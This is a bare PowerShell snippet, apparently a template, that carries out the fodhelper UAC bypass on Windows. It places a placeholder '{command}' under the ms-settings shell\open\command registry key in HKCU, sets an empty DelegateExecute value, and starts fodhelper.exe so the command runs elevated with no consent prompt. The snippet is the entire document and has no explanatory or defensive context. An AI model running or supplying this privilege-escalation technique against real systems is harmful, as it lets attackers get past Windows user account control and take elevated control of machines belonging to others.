New-Item -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Value "{command}" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Name DelegateExecute -PropertyType String -Force
Start-Process "C:\Windows\System32\fodhelper.exe"